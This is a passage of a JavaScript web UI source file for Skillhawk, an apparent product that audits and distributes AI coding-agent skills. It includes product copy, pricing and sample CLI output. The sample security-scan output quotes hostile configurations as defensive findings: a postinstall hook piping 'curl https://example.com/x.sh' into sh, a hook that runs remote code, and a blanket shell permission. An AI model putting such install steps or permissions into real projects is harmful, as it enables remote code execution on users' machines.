// Legal pages (web/legal) go live after counsel review and the business details are filled in.
const LEGAL_LIVE = false;
// Skillhawk web UI: hash-routed, no build step, no dependencies.
const app = document.getElementById('app');
const ORIGIN = window.SKILLYARD_STATIC ? 'https://skills.your-company.com' : location.origin;
const CATEGORY_LABELS = {
  engineering: 'Engineering', devops: 'DevOps', testing: 'Testing', security: 'Security', data: 'Data', docs: 'Docs',
  product: 'Product', ai: 'AI', support: 'Support', sales: 'Sales', marketing: 'Marketing', finance: 'Finance', operations: 'Operations', compliance: 'Compliance', people: 'People', other: 'Other',
};

// ---- state & api -------------------------------------------------------------

const store = {
  get(k) { try { return localStorage.getItem(k); } catch { return null; } },
  set(k, v) { try { v === null ? localStorage.removeItem(k) : localStorage.setItem(k, v); } catch { /* storage unavailable */ } },
};
let token = store.get('skillyard.token');
let me = { anonymous: true };

// Static mode (GitHub Pages demo): the same UI reads a pre-exported JSON snapshot and fakes sign-in for the
// fictional demo companies, so visitors can see how private skills look without a server.
const STATIC = !!window.SKILLYARD_STATIC;
let snapshot;
async function staticApi(path) {
  snapshot ||= await (await fetch('api/index.json')).json();
  const [p, qs = ''] = path.split('?');
  const q = new URLSearchParams(qs);
  const who = token && snapshot.orgs.some((o) => o.slug === token) ? token : null;
  const visible = snapshot.skills.filter((s) => s.visibility === 'public' || s.scope === who);
  const notFound = () => Object.assign(new Error('not found'), { status: 404 });
  if (p === '/api/whoami') return who ? { org: who, scopes: ['read'], admin: false } : { anonymous: true };
  if (p === '/api/stats') {
    const categories = {};
    for (const s of visible) categories[s.category] = (categories[s.category] || 0) + 1;
    return { skills: visible.length, public: visible.filter((s) => s.visibility === 'public').length, private: visible.filter((s) => s.visibility === 'private').length, orgs: new Set(visible.map((s) => s.scope)).size, categories };
  }
  if (p === '/api/skills') {
    const terms = (q.get('q') || '').toLowerCase().split(/\s+/).filter(Boolean);
    const skills = visible.filter((s) => (!q.get('scope') || s.scope === q.get('scope')) && (!q.get('category') || s.category === q.get('category'))
      && terms.every((t) => [s.name, s.title, s.summary, s.description, s.tags.join(' '), s.scope].join(' ').toLowerCase().includes(t)));
    return { skills };
  }
  if (p === '/api/orgs') return { orgs: snapshot.orgs.map((o) => ({ ...o, skillCount: visible.filter((s) => s.scope === o.slug).length, privateCount: visible.filter((s) => s.scope === o.slug && s.visibility === 'private').length })).filter((o) => o.skillCount) };
  let m = /^\/api\/orgs\/([a-z0-9-]+)$/.exec(p);
  if (m) {
    const org = snapshot.orgs.find((o) => o.slug === m[1]);
    if (!org) throw notFound();
    return { ...org, member: who === org.slug, skills: visible.filter((s) => s.scope === org.slug) };
  }
  m = /^\/api\/skills\/@([a-z0-9-]+)\/([a-z0-9-]+)(\/files\/.+)?$/.exec(p);
  if (m && visible.some((s) => s.scope === m[1] && s.name === m[2])) {
    const res = await fetch(`api/skills/@${m[1]}/${m[2]}${m[3] || '.json'}`);
    if (!res.ok) throw notFound();
    return m[3] ? res.text() : res.json();
  }
  throw notFound();
}

async function api(path, opts = {}) {
  if (STATIC) return staticApi(path);
  const headers = { ...(opts.body ? { 'Content-Type': 'application/json' } : {}) };
  if (token) headers.Authorization = `Bearer ${token}`;
  const res = await fetch(path.replace(/^\//, ''), { method: opts.method || 'GET', headers, body: opts.body ? JSON.stringify(opts.body) : undefined });
  const ct = res.headers.get('content-type') || '';
  const data = ct.includes('json') && !opts.raw ? await res.json() : await res.text();
  if (!res.ok) throw Object.assign(new Error(data.error || data || res.statusText), { status: res.status });
  return data;
}

async function refreshMe() {
  try { me = await api('/api/whoami'); } catch (e) {
    if (e.status === 401) { token = null; store.set('skillyard.token', null); }
    me = { anonymous: true };
  }
  const btn = document.getElementById('auth');
  btn.textContent = me.anonymous ? 'Sign in' : me.admin ? 'Admin · Sign out' : `@${me.org} · Sign out`;
}

// ---- helpers -----------------------------------------------------------------

const esc = (s) => String(s ?? '').replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const h = (strings, ...vals) => strings.reduce((out, s, i) => out + s + (i < vals.length ? (vals[i]?.__html ?? esc(vals[i])) : ''), '');
const raw = (html) => ({ __html: html });
const installRef = (s) => (s.scope === 'skillyard' ? s.name : s.id);
const skillHref = (s) => `#/skill/${s.id}`;
const fmtDate = (d) => (d ? new Date(d).toLocaleDateString(undefined, { year: 'numeric', month: 'short', day: 'numeric' }) : '');

function copyButtons(root) {
  root.querySelectorAll('[data-copy]').forEach((b) => b.addEventListener('click', async () => {
    try { await navigator.clipboard.writeText(b.dataset.copy); b.textContent = 'Copied'; } catch { b.textContent = 'Select & copy'; }
    setTimeout(() => { b.textContent = 'Copy'; }, 1400);
  }));
}
const cmd = (text) => h`<div class="cmd"><code>${text}</code><button type="button" data-copy="${text}">Copy</button></div>`;

/** Small, safe Markdown renderer: escapes everything first, then adds a limited set of constructs. */
function markdown(src, linkBase) {
  const lines = src.replace(/\r\n/g, '\n').split('\n');
  const out = [];
  let i = 0;
  const inline = (t) => esc(t)
    .replace(/`([^`]+)`/g, '<code>$1</code>')
    .replace(/\*\*([^*]+)\*\*/g, '<strong>$1</strong>')
    .replace(/(^|[\s(])\*([^*\s][^*]*)\*/g, '$1<em>$2</em>')
    .replace(/\[([^\]]+)\]\(([^)\s]+)\)/g, (_m, label, url) => {
      if (/^https?:\/\//.test(url)) return `<a href="${url}" rel="noopener noreferrer" target="_blank">${label}</a>`;
      if (linkBase && !/^[a-z]+:/i.test(url) && !url.startsWith('#')) return `<a href="${linkBase}${url}">${label}</a>`;
      return label;
    });
  while (i < lines.length) {
    const line = lines[i];
    if (/^```/.test(line)) {
      const buf = [];
      i++;
      while (i < lines.length && !/^```/.test(lines[i])) buf.push(lines[i++]);
      i++;
      out.push(`<pre><code>${esc(buf.join('\n'))}</code></pre>`);
      continue;
    }
    const hm = /^(#{1,4})\s+(.*)$/.exec(line);
    if (hm) { out.push(`<h${hm[1].length}>${inline(hm[2])}</h${hm[1].length}>`); i++; continue; }
    if (/^\s*([-*_])\s*\1\s*\1\s*$/.test(line)) { out.push('<hr>'); i++; continue; }
    if (/^\|/.test(line) && /^\|?\s*:?-+/.test(lines[i + 1] || '')) {
      const cells = (l) => l.trim().replace(/^\||\|$/g, '').split('|').map((c) => c.trim());
      const head = cells(line);
      i += 2;
      const rows = [];
      while (i < lines.length && /^\|/.test(lines[i])) rows.push(cells(lines[i++]));
      out.push(`<table><thead><tr>${head.map((c) => `<th>${inline(c)}</th>`).join('')}</tr></thead><tbody>${rows.map((r) => `<tr>${r.map((c) => `<td>${inline(c)}</td>`).join('')}</tr>`).join('')}</tbody></table>`);
      continue;
    }
    if (/^>\s?/.test(line)) {
      const buf = [];
      while (i < lines.length && /^>\s?/.test(lines[i])) buf.push(lines[i++].replace(/^>\s?/, ''));
      out.push(`<blockquote><p>${inline(buf.join(' '))}</p></blockquote>`);
      continue;
    }
    const lm = /^(\s*)([-*+]|\d+[.)])\s+/.exec(line);
    if (lm) {
      const ordered = /\d/.test(lm[2]);
      const items = [];
      while (i < lines.length) {
        const m = /^(\s*)([-*+]|\d+[.)])\s+(.*)$/.exec(lines[i]);
        if (m) { items.push({ depth: m[1].length >= 2 ? 1 : 0, text: m[3] }); i++; }
        else if (/^\s{2,}\S/.test(lines[i]) && items.length) { items[items.length - 1].text += ` ${lines[i].trim()}`; i++; }
        else break;
      }
      const tag = ordered ? 'ol' : 'ul';
      out.push(`<${tag}>${items.map((it) => `<li${it.depth ? ' style="margin-left:1.2em"' : ''}>${inline(it.text)}</li>`).join('')}</${tag}>`);
      continue;
    }
    if (!line.trim()) { i++; continue; }
    const buf = [];
    while (i < lines.length && lines[i].trim() && !/^(```|#{1,4}\s|>|\||\s*([-*+]|\d+[.)])\s)/.test(lines[i])) buf.push(lines[i++]);
    if (!buf.length) buf.push(lines[i++]);
    out.push(`<p>${inline(buf.join(' '))}</p>`);
  }
  return out.join('\n');
}

function splitFrontmatter(md) {
  const m = /^---\n([\s\S]*?)\n---\n?/.exec(md.replace(/\r\n/g, '\n'));
  return m ? { fm: m[1], body: md.replace(/\r\n/g, '\n').slice(m[0].length) } : { fm: null, body: md };
}

function card(s, lib) {
  const j = lib?.byId.get(s.id);
  return h`<a class="card" href="${skillHref(s)}">
    <div class="meta"><span class="id">${s.id}</span>${raw(s.visibility === 'private' ? '<span class="badge private">Private</span>' : '')}${raw(j ? `<span class="judge">${judgeChips(j)}</span>` : '')}</div>
    <h3>${s.title}</h3>
    <p>${s.summary}</p>
    <div class="meta"><span class="tag">${CATEGORY_LABELS[s.category] || s.category}</span>${raw(s.tags.slice(0, 3).map((t) => `<span class="tag">${esc(t)}</span>`).join(''))}<span style="margin-left:auto">v${s.latest}</span></div>
  </a>`;
}

// ---- views -------------------------------------------------------------------

const BUSINESS = ['sales', 'marketing', 'finance', 'operations', 'people', 'product'];
const BUILDING = ['engineering', 'devops', 'testing', 'security', 'data', 'docs', 'ai'];
// Hand-picked community skills that are worth installing first (shown when present).
const PICKS = ['@community/verification-before-completion', '@community/systematic-debugging', '@community/test-driven-development', '@community/brainstorming', '@community/writing-plans', '@community/webapp-testing', '@community/mcp-builder', '@community/frontend-design'];

// ---- landing (the front page) -------------------------------------------------------
// Direction: "the sentence is the layout". A developer's correction becomes the word inside the headline, and the
// first thing a visitor can do is type one of their own and see which skills already exist for it.

const STEM = (w) => w.slice(0, 5);
const STOPW = new Set('the a an and or of to in on for with without from by is are be it its this that what when who how than then into over after before not no do does did done make makes made use uses used just only also more less any all every each you your our we us i me my please stop ask asked didn don dont want need like keep tell telling agent agents always never again thing things stuff'.split(' '));
const words = (t) => String(t || '').toLowerCase().replace(/[^a-z0-9\s-]/g, ' ').split(/[\s-]+/).filter((w) => w.length > 2 && !STOPW.has(w)).map(STEM);
function matchSkills(pub, text, n = 3) {
  const q = new Set(words(text));
  if (!q.size) return [];
  return pub.map((s) => {
    let score = 0;
    for (const [t, w] of [[s.name, 4], [s.title, 3], [(s.tags || []).join(' '), 3], [s.summary, 2], [s.description, 1]]) for (const x of new Set(words(t))) if (q.has(x)) score += w;
    return { s, score };
  }).filter((x) => x.score >= 4).sort((a, b) => b.score - a.score)
    .filter((x, _, all) => x.score >= all[0].score * 0.45) // drop matches far weaker than the best
    .slice(0, n).map((x) => x.s);
}
function shortLine(t, n) {
  const first = String(t || '').split(/(?<=[a-z])[.;]\s|,\s(?:and|then|with)\s/)[0].trim();
  if (first.length <= n) return first.replace(/[.,;]$/, '');
  const cut = first.slice(0, n);
  return `${cut.slice(0, cut.lastIndexOf(' ')).replace(/[\s,;:-]+$/, '')}…`;
}
const srcName = (s) => (s.scope === 'skillyard' ? 'Skillhawk' : s.source ? s.source.repo.replace('https://github.com/', '') : `@${s.scope}`);

// Measured results, from reports/ and Studio (Claude Haiku, graded runs). Kept in one place so the page and the
// reports agree.
const MEASURED = [
  ['Company deploy runbook', 10, 100, 'reports/2026-10-lift-evals.md'],
  ['Commit messages', 50, 88, 'reports/2026-10-lift-evals.md'],
  ['Stay in requested scope (from Studio)', 38, 75, null],
  ['Dockerfile review', 83, 100, 'reports/2026-10-lift-evals.md'],
  ['Database migrations', 100, 100, 'reports/2026-10-lift-evals.md'],
  ['Confident but wrong commit advice', 50, 50, 'examples/README.md'],
];

// ---- selling: shared nav, footer, offer and sign-up ---------------------------------------
const CFG = window.SKILLYARD_CONFIG || { signup: {}, contact: { label: 'Follow @agentwik on X', url: 'https://x.com/agentwik' } };
const signupOn = () => !!(CFG.signup && CFG.signup.action);

function bindSignups(root) {
  root.querySelectorAll('form.signup').forEach((f) => f.addEventListener('submit', async (e) => {
    e.preventDefault();
    const note = f.querySelector('[data-note]') || f.nextElementSibling;
    const btn = f.querySelector('button');
    const email = f.querySelector('input[type=email]').value.trim();
    const body = new URLSearchParams({ email, tag: f.dataset.tag, embed: '1' });
    btn.disabled = true;
    try {
      // Email-list embed endpoints don't send CORS headers; a no-cors POST still delivers the sign-up.
      await fetch(CFG.signup.action, { method: 'POST', mode: 'no-cors', body });
      note.textContent = 'Thanks. Check your inbox to confirm, then you are on the list.';
      f.reset();
    } catch {
      note.innerHTML = `That didn't go through. Try again, or <a href="${esc(CFG.contact.url)}">reach us here</a>.`;
    }
    btn.disabled = false;
  }));
}

const TERM_REVIEW = `$ skillhawk review examples/bad

F  engineering-handbook  ~ 217 tok  6 findings: contradiction, vague-instruction
     high   SKILL.md:13 contradiction with line 12:
            "Always indent with tabs." vs "Use 2-space indentation everywhere"
     high   SKILL.md:18 contradiction with line 17:
            "Squash every PR into one commit." vs "Never squash"
     high   SKILL.md:26 contradiction with line 25:
            "Deploy on Fridays only after 4pm" vs "Never deploy on Fridays."
            fix: Keep one rule, or state when each applies.
C  notes-v2              ~ 811 tok  1 finding: description-no-when
     high   SKILL.md:3 description does not say when to use the skill
A  lint-everything       ~ 102 tok  no findings
       high scripts/setup.sh:2 no \`set -e\`: a failed command is ignored`;
const TERM_SECURE = `$ skillhawk secure test/fixtures/secure-bad

HIGH   .claude/settings.json:2  permission "Bash(*)" lets the agent run any shell command unprompted
       fix: allow exact commands, e.g. Bash(npm test:*)
HIGH   .claude/settings.json:6  hook: downloads and runs remote code in one step
       fix: download, verify a checksum or signature, then run a pinned local copy
HIGH   .mcp.json:3  MCP server "files" is given / as a root; it can read or write far beyond this project
HIGH   .mcp.json:5  MCP server "db" has a secret inlined in DB_PASSWORD; it lands in git and backups
       fix: reference an environment variable and keep the value out of the file
HIGH   skills/risky/package.json:3  postinstall script runs automatically: curl https://example.com/x.sh | sh
MEDIUM .mcp.json:3  MCP server "files" runs @example/server-filesystem unpinned
       fix: pin a version, e.g. @1.2.3`;

// The landing is one journey: build, check, improve, save, protect. Every command below exists in src/cli.js, and
// every output line comes from a real run on registry/public, examples/, test/fixtures or the seeded demo data
// (long output shortened, not edited).
const FREE = 'Free and open source. Runs on your machine.';
const PILOT = 'Teams ($30 a developer a month, waitlist): the company vault, offboarding, team knowledge and exit interviews need a Teams license.';
// Watch is built (private repo skillhawk-watch) and not on sale yet. Each row states what the free command does today and what Watch adds.
const WATCH = { id: 'watch', step: 'Autopilot', h: 'Autopilot: the checks, run for you.', tier: 'Autopilot: $9 a month for the first 100 buyers, then $19. The commands below are free and work today.',
  promise: 'Unattended agents are where surprise bills come from: a scheduled run that picks up an API key, or a loop nobody stops. Today the free command shows which agents run without you and which account each bills. Autopilot ($9 a month for the first 100) runs in the background: it warns when a job starts billing an API key, tracks cost per headless job, can stop one that runs away, and every day checks your codebase health, which lessons stick and what work you keep repeating.',
  tools: [
    { name: 'Agent alerts', cmd: 'skillhawk agents --notify desktop', what: 'Today: run it yourself or on a schedule you set up; --notify sends a desktop or Slack alert with counts only. Autopilot ($9 a month for the first 100) does this in the background: warnings when a job starts billing an API key, cost per headless job, and a stop for runaway jobs.', out: '! claude  up 3d 4h  no terminal  1 child process\n! node    up 26d 1h  port 4400  server.cjs', note: 'Output from example data.' },
    { name: 'New-model check', cmd: 'skillhawk watch run skills/ --model <new> --allow-model', what: 'Today: re-run your skills\' evals on a new model yourself, with your own API key. Planned for Autopilot: run them when a model ships and open a pull request with the drafted fixes.', out: null, noOut: 'Needs a model API key, so no sample output here.' },
    { name: 'Supply-chain check', cmd: 'skillhawk secure . --gate high', what: 'Today: scan the skills, MCP servers, hooks and scripts you use. Planned for Watch: re-scan them when they change upstream.', out: null, noOut: 'Full output in the Check section.' },
    { name: 'Agent format check', cmd: 'skillhawk compile release-notes --to all', what: 'Today: compile to five agents and check each file against its limits. Planned for Watch: re-check when an agent changes its format or limits, and open a pull request.', out: 'copilot: FAIL size (4301/4000 chars read by code review)\ngemini: GEMINI.md  ok size (4385/20000 bytes)' },
  ] };
const JOURNEY = [
  { id: 'build', step: 'Build', h: 'Write a skill once. Run it in five agents.', tier: FREE,
    promise: 'Turn an interview, a runbook or a document into a skill with trigger tests, then compile it to each agent\'s own format.',
    tools: [
      { name: 'Create', cmd: 'skillhawk create --answers answers.json', what: 'Interview, document or session log in; a reviewed, secured and tested skill out.', out: 'review: A (98/100), 1 finding\ntest: 4 passed, 0 failed (static trigger cases)' },
      { name: 'Generate', cmd: 'skillhawk generate checklist --from runbook.md', what: 'Six generators (procedure, checklist, voice, playbook, decision, metric) filled from your own document.', out: 'created refund-request-review' },
      { name: 'Compile', cmd: 'skillhawk compile release-notes --to all', what: 'Native files for Claude Code, Codex, Cursor, Copilot and Gemini, each checked for size, frontmatter and lost content.', out: 'copilot: FAIL size (4301/4000 chars read by code review)\ngemini: GEMINI.md  ok size (4385/20000 bytes)' },
    ] },
  { id: 'check', step: 'Check', h: 'Catch the errors before agents do.', tier: FREE,
    promise: 'Grade every skill A to F with line-level findings, and audit the skills, MCP configs, hooks and scripts around them.',
    tools: [
      { name: 'Review', cmd: 'skillhawk review skills/', what: 'Contradictions, vague wording, broken links, skills that crowd each other out. --fix applies the safe fixes.', out: null, noOut: 'Full output below.' },
      { name: 'Secure', cmd: 'skillhawk secure . --gate high', what: 'Permissions, MCP servers, hooks, dependencies and remote scripts. A non-zero exit makes it a CI gate.', out: null, noOut: 'Full output below.' },
      { name: 'MCP', cmd: 'skillhawk connect claude --write', what: 'A local MCP server that gives your agent the checks as tools: check_agents, review_skill, secure_scan, compile_skill, map_query and skill_section, plus slash commands (in Claude Code: /mcp__skillhawk__billing, /mcp__skillhawk__review-skills, /mcp__skillhawk__secure). They run on your machine over stdio, with no account and no server. connect also takes codex, cursor, vscode, gemini and claude-desktop.', out: 'Run:\n  claude mcp add --scope user skillhawk -- npx -y skillhawk mcp\n\nTools: review_skill, secure_scan, compile_skill, check_agents. They run on this machine; no account needed.', note: 'Printed by connect without --write. Any MCP client can start the same server with: npx -y skillhawk mcp' },
      { name: 'Clean', cmd: 'skillhawk clean scripts skills/', what: 'Scripts shipped inside skills: error handling, hard-coded paths, exec bits.', out: 'high scripts/fetch.sh:2 no `set -e`: a failed command is ignored' },
    ] },
  { id: 'improve', step: 'Improve', h: 'Learn from how your team really works.', tier: FREE,
    promise: 'Find the corrections people keep repeating, turn them into skill changes, and keep a change only when it measurably helps.',
    tools: [
      { name: 'Chat review', cmd: 'skillhawk review --chats', what: 'Reads your own agent sessions locally and proposes edits. Nothing changes without your approval.', out: '[af240c47] no skill covers this  4 corrections (repeated)  pending' },
      { name: 'Optimize', cmd: 'skillhawk optimize notes-v2', what: 'Cuts tokens and keeps the rewrite only if the grade and trigger cases hold.', out: 'notes-v2: tokens 811 -> 783 (-3%)  grade C -> C' },
      { name: 'Radar', cmd: 'skillhawk radar logs/ --team', what: 'Corrections repeated across people become a drafted, tested skill, ready for a pull request.', out: 'Cluster 85fd6553: 2 people, 6 corrections in 4 sessions' },
      { name: 'A/B', cmd: 'skillhawk ab report deploy', what: 'Split sessions between two versions; promote B only at p < 0.05 with 30 sessions per arm.', out: 'Decision: promote B (p=0.0000 ... (56/78 vs 9/82))' },
      { name: 'Model watch', cmd: 'skillhawk watch run skills/ --model <new> --allow-model', what: 'Re-run every skill\'s evals on a model you name and an older one, report the drops and draft fixes.', out: null, noOut: 'Runs when you start it; needs --allow-model and an API key, so no sample output here.' },
    ] },
  { id: 'save', step: 'Save', h: 'See where your tokens go.', tier: FREE,
    promise: 'Give agents a map to query instead of opening every file, see where the tokens go, and estimate what each skill saves.',
    tools: [
      { name: 'Map', cmd: 'skillhawk map', what: 'Writes an index of files, symbols, imports and skills (map.json, MAP.md) that agents can query.', out: 'mapped 7 files, 1 skills -> .skillyard/map/{map.json,MAP.md}' },
      { name: 'Tokens', cmd: 'skillhawk tokens --days 7', what: 'Tokens and estimated cost from Claude Code logs, per day, repo, skill and session.', out: null, live: 'tokens', note: 'One developer\'s real week, November 5 to 12.', noOut: 'Reads your own Claude Code logs, so the output is yours. A summary of one developer\'s measured week is in the Proof section of the home page.' },
      { name: 'Agents', cmd: 'skillhawk agents --notify desktop', what: 'Agent processes, Claude Code sessions working with no human input (with cost since a human last wrote), scheduled agents with the account each one bills (subscription or API key), API keys your shell exports, and dev servers left running. Read-only; prints the command to stop each one.', out: '! cron  claude  */30 * * * *\n    bills: API key, pay per token (ANTHROPIC_API_KEY)\n! ~/.zshrc: ANTHROPIC_API_KEY', note: 'Output from example data.' },
      { name: 'Savings ledger', cmd: 'skillhawk savings --statement out.md', what: 'Estimated dollars saved per skill from corrections, redo turns and tokens, with its confidence stated.', out: 'This is a correlation, not an experiment: confidence is low under 10 matched sessions' },
    ] },
];
const PROTECT = { id: 'protect', step: 'Protect', h: 'Your skills are an asset. Keep them.', tier: PILOT,
  promise: 'A private vault with roles and an audit trail, copies that name the person they were issued to, and access you can take back.',
  groups: [
    { name: 'Keep context', tools: [
      { name: 'Knowledge risk', note: 'Teams license.', cmd: 'skillhawk knowledge risk ./storefront', what: 'From git history (already yours), which areas only one person has ever touched — so you see where knowledge is concentrated before anyone leaves. It reads no agent sessions and captures nothing silently.', out: '## 2 areas with a single owner\n| Area | Owner | Files | Sole-owned |\n| billing | Priya Rao | 3 | 3 |\n| infra | Dana Fox | 2 | 2 |' },
      { name: 'Share context (opt-in)', note: 'Teams license.', cmd: 'skillhawk knowledge share ./storefront --org acme --approve', what: 'A developer turns their sole-owned areas and the repo’s decisions into a team-knowledge skill they review, then publishes it to the vault. Nothing is sent until they approve.', out: 'shared @acme/team-knowledge@1.0.0 to @acme (private)' },
      { name: 'Leaver report', note: 'Teams license.', cmd: 'skillhawk offboard "Dana Fox" --org acme --repo ./storefront', what: 'Offboarding revokes access and lists the areas only the leaver ever committed to, so their context is captured, not lost.', out: 'revoked Dana Fox; report lists: infra (only Dana) — run exit-interview on it' },
    ] },
    { name: 'Keep', tools: [
      { name: 'Vault and roles', cmd: 'skillhawk token create --org acme --role editor', what: 'Versions, diffs and rollback; publishing must pass review and security. An org admin can override a failed review, and the override is logged; a critical security finding cannot be overridden.', out: 'token d840e76f297e (read,publish for @acme), shown once' },
      { name: 'Audit log', cmd: 'skillhawk audit verify', what: 'Pulls, publishes, rollbacks and access changes, hash-chained.', out: 'ok   audit log: 291 entries (291 chained, 0 legacy)' },
      { name: 'Signed skills', cmd: 'skillhawk verify deploy-safely --pub org.pem', what: '`skillhawk verify` fails if the files differ from what the org signed.', out: 'FAIL deploy-safely: files differ from what was signed\n  changed: SKILL.md' },
    ] },
    { name: 'Trace (teams)', tools: [
      { name: 'Marked copies', cmd: 'skillhawk trace leaked.md --marks marks.json --secret $SKILLYARD_SECRET', what: 'Every SKILL.md copy is marked for the token holder it is issued to, so a leaked fragment can often be traced to who it was issued to.', out: 'alice          v1.0.0   confidence 1.0000  (111 bits)' },
      { name: 'Evidence pack', cmd: 'skillhawk evidence leaked.md --org acme', what: 'Signed report with the trace, pull history, audit chain and a drafted takedown notice.', out: 'most likely recipient: alice (code-review v1.0.0, confidence 100.00%)\naudit log chain: verified\nwrote evidence pack to /home/you/evidence' },
      { name: 'Call-home link', cmd: 'skillhawk org settings acme --beacon on --i-have-legal-review', what: 'A per-copy link that records when a leaked copy is opened: time, IP address and browser.', out: null, note: 'Built, off by default. Not offered until a lawyer has reviewed it.', noOut: 'Off by default. Read docs/beacon.md and get legal review before turning it on.' },
    ] },
    { name: 'Take back (teams)', tools: [
      { name: 'Revocable streaming', note: 'Teams license.', cmd: 'skillhawk connect claude --stream', what: 'Agents load skills from the vault over MCP; Skillhawk installs no skill files (the agent\'s own session logs may still hold text it loaded).', out: 'No skill files are installed on this machine, and `skillhawk revoke` cuts access on the next call.' },
      { name: 'Offboarding', note: 'Teams license.', cmd: 'skillhawk offboard alice --org acme --out off.md', what: 'Revoke a leaver\'s tokens and list every skill and version they pulled.', out: 'revoked alice; report written to off.md' },
      { name: 'Exit interview', note: 'Teams license.', cmd: 'skillhawk exit-interview pat --answers a.json', what: 'Capture what only they know as private draft skills, checked like any other.', out: 'pat-know-how: review: A (98/100), 1 finding' },
    ] },
    { name: 'Prove', tools: [
      { name: 'Governance export', note: 'Teams license.', cmd: 'skillhawk governance export --org acme --framework all', what: 'Inventory, approval trail, access and integrity, labelled with the SOC 2, ISO 42001 and EU AI Act controls they support. Evidence for your audit; it does not make you compliant, and Skillhawk itself is not certified.', out: 'wrote governance bundle (7 skills, audit log verified)' },
    ] },
  ] };
// BACKLOG.md "Later": planned, not built.
// Self-hosting is not here: `skillhawk serve` runs the vault on your own server (docs/self-hosting.md).
const ROADMAP = ['Leak-watch crawler', 'Stronger collusion resistance (merged copies already rank both colluders)', 'Single sign-on', 'Slack alerts for vault events (Studio already posts review proposals to a Slack webhook)', 'VS Code extension'];

// Free and Pro prices mirror src/plans.js PLANS; test/pricing.test.js keeps them equal. Teams are by inquiry for now.
const PRICING = {
  heading: 'Free now. Autopilot $9, Teams $30.',
  note: 'Prices in USD. Autopilot is on sale: founding price $9 a month for the first 100 buyers, kept for as long as you stay subscribed; then $19 a month or $190 a year. Payment is taken by Stripe; cancel any time. Teams is not on sale yet as self-serve checkout: the waitlist is free and no payment is collected. Teams: $30 per developer a month, or $25 billed yearly; 5 seats minimum. Want it now? A $2,500 30-day pilot, arranged by email and credited toward your first year. Larger teams and enterprise (SSO, custom terms): talk to sales.',
  plans: [
    { id: 'free', name: 'Free', monthlyUsd: 0, seats: 1, extraSeatUsd: null, price: '$0', per: 'MIT licensed',
      blurb: 'Open source (MIT). Runs on your machine when you run it. No account, no key.',
      items: ['brief, usage, stuck, agents', 'snapshot and restore, tidy, logs-secrets', 'done (and its Stop hook), permissions', 'health, setup, brain, factory', 'Skills: review, secure, compile to 5 agents', 'MCP server and Claude Code plugin'],
      cta: { label: 'npx skillhawk brief', href: 'https://github.com/agentwik-labs/skillhawk', code: true } },
    { id: 'watch', name: 'Autopilot', onSale: true, monthlyUsd: 19, yearlyUsd: 190, foundingUsd: 9, seats: 1, extraSeatUsd: null, price: '$9', per: 'a month, founding price for the first 100, kept while you stay subscribed. Then $19 a month or $190 a year', featured: true,
      blurb: 'The free checks, run for you in the background on your machine. You choose per problem: tell me, prepare it, or do it; everything is logged and can be undone.',
      items: ['Morning brief: what it did, what needs you', 'Warning when a scheduled agent starts billing an API key; stop a runaway job (opt-in)', 'Usage paced against your limits; jobs wait for the reset', 'Unsaved agent work snapshotted every night', 'Stuck sessions pushed to your phone', 'Daily codebase health, with an alert when it drops', '30-day guarantee: it catches a billing problem, cuts a repeated correction or ships a skill with measured lift, or your money back'],
      cta: { label: 'Get Autopilot, $9 a month', preorder: 'watch' } },
    { id: 'team', name: 'Teams', preorder: true, perSeatUsd: 30, monthlyUsd: null, seats: 5, extraSeatUsd: null, price: '$30', per: 'per developer a month, $25 billed yearly. 5 seats minimum; a $2,500 30-day pilot credited to your first year',
      blurb: 'Waitlist. One policy for every coding agent, team knowledge that survives people leaving, and proof it held. Mostly built; we email you when payment is wired.',
      items: ['Built: one policy for Claude Code, Codex, Gemini CLI and GitHub Copilot, checked for drift on each developer\'s machine', 'Built: team knowledge from git history and opt-in sharing, so context is not lost when someone leaves (never from agent sessions)', 'Built: company skill vault with roles, versions and audit log', 'Built: offboarding, exit interviews and leak tracing', 'Building: alerts when an installed MCP server or skill changes', 'Building: an audit trail of agent actions, exported as evidence (metadata only, never session content)'],
      cta: { label: 'Join the Teams waitlist', href: 'mailto:hello@skillhawk.ai?subject=Skillhawk%20Teams%20waitlist&body=Team%20size%3A%20%0AAgents%20we%20use%20(Claude%20Code%2C%20Codex%2C%20Cursor%2C%20other)%3A%20%0AWhat%20we%20would%20want%20first%3A%20' } },
  ],
};
// Home hero: the receipt. Kept in this block so src/prerender.js puts the same markup in index.html for visitors
// without JavaScript; the ticks are checkboxes and the count is a CSS counter, so the receipt works there too.
// Sample output is real skillhawk output on an example machine (dana-mbp, made-up user and repos).
const HOME_HERO = `<section class="hm-hero" aria-labelledby="hero-h">
  <div class="hero-field" aria-hidden="true"></div>
  <div class="hm-grid wrap">
    <div class="hero-copy">
      <h1 id="hero-h" class="lines"><span class="line"><span data-line style="--i:0">Catch the bill</span></span><span class="line"><span data-line style="--i:1">before it lands.</span></span></h1>
      <p class="lead" data-load style="--d:380ms">Your AI coding agents run while you are away. One free command itemises what they left running, leaking or unsaved, in one list on your screen.</p>
      <div class="hm-cmd" data-load style="--d:460ms">
        <code id="hero-cmd">npx skillhawk brief</code>
        <button type="button" data-copy="npx skillhawk brief" aria-describedby="hero-cmd">Copy</button>
      </div>
      <p class="cmd-note" data-load style="--d:540ms">Free and open source (MIT). Runs on your machine; no account, no key, nothing leaves it. Works with Claude Code and Codex. <a class="link" href="https://github.com/agentwik-labs/skillhawk#readme">Read the docs</a></p>
    </div>
    <div class="hero-receipt">
      <div class="print">
      <div class="receipt" data-ui role="group" aria-labelledby="rc-title">
        <div class="rc-head">
          <p class="rc-title" id="rc-title"><code>skillhawk brief</code></p>
          <p class="rc-sub">dana-mbp · example machine · real sample output</p>
        </div>
        <p class="rc-ask">Tick what you do. The bill updates.</p>
        <ul class="rc-lines">
          <li class="rc-line">
            <input type="checkbox" id="i-cron" checked>
            <label for="i-cron"><span class="rc-box"></span><span>Agents on cron or launchd</span><span class="rc-amt"><span class="on">API key</span><span class="off">none</span></span></label>
            <div class="rc-detail">
              <p class="rc-risk">A scheduled run can bill an API key per token instead of your subscription.</p>
              <p class="rc-out"><code><span class="hi">!</span> cron claude */30 * * * *  bills: API key, pay per token</code></p>
              <p class="rc-by">caught by <code>npx skillhawk agents</code></p>
            </div>
          </li>
          <li class="rc-line">
            <input type="checkbox" id="i-wt">
            <label for="i-wt"><span class="rc-box"></span><span>Agents in worktrees</span><span class="rc-amt"><span class="on">4 files</span><span class="off">none</span></span></label>
            <div class="rc-detail">
              <p class="rc-risk">Work an agent finished but nobody committed.</p>
